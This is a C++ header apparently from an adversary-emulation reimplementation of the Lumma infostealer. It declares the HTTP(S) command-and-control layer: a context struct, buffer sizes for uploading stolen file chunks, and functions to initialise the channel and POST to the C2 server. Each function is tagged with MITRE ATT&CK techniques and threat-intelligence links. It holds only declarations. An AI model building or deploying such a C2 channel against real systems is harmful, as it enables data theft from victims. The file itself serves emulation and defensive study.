/*
 * This file defines functionality for HTTP(S) C2 comms
 */

#pragma once

#include "functions.hpp"
#include "logger.hpp"
#include <winhttp.h>

#define COMMS_HEAP_SIZE (1024*1024) // 1 MB
#define COMMS_RESP_BUF_SIZE (128*1024) // 128KB
#define COMMS_POST_DATA_BUF_SIZE (21*1024*1024) // 21MB
#define COMMS_MAX_FILE_CHUNK_SIZE (20*1024*1024) // 20MB

#define COMMS_NON_SUCCESS_STATUS_CODE 0x53030

struct comms_context {
    func_pointers* fp;
    logger_ctx* log_ctx;
    HINTERNET h_session;
    HINTERNET h_connect;
    HANDLE h_heap;
    char* resp_buf;
    size_t last_resp_len;
    char* post_buf;
    bool use_https;
};

/*
 * InitializeComms:
 *      About:
 *          Initializes HTTP(S) communications channel with the C2 server.
 *          To tear down, call CommsCleanup with the same ctx parameter.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      MITRE ATT&CK Techniques:
 *          T1071.001: Application Layer Protocol: Web Protocols
 *          T1573.002: Encrypted Channel: Asymmetric Cryptography
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD InitializeComms(func_pointers* fp, comms_context* ctx);

/*
 * CommsCleanup:
 *      About:
 *          Cleans up the comms_context struct that was set up from a previous InitializeComms call.
 *      MITRE ATT&CK Techniques:
 *          T1071.001: Application Layer Protocol: Web Protocols
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
void CommsCleanup(comms_context* ctx);

/*
 * PerformHttpPost:
 *      About:
 *          Performs an HTTP(S) POST request to the /api URI for the C2 server.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *          Stores response in ctx->resp_buf and response size (in bytes) in ctx->last_resp_len
 *      MITRE ATT&CK Techniques:
 *          T1071.001: Application Layer Protocol: Web Protocols
 *          T1573.002: Encrypted Channel: Asymmetric Cryptography
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD PerformHttpPost(comms_context* ctx, LPCWSTR headers, LPVOID body, DWORD body_len);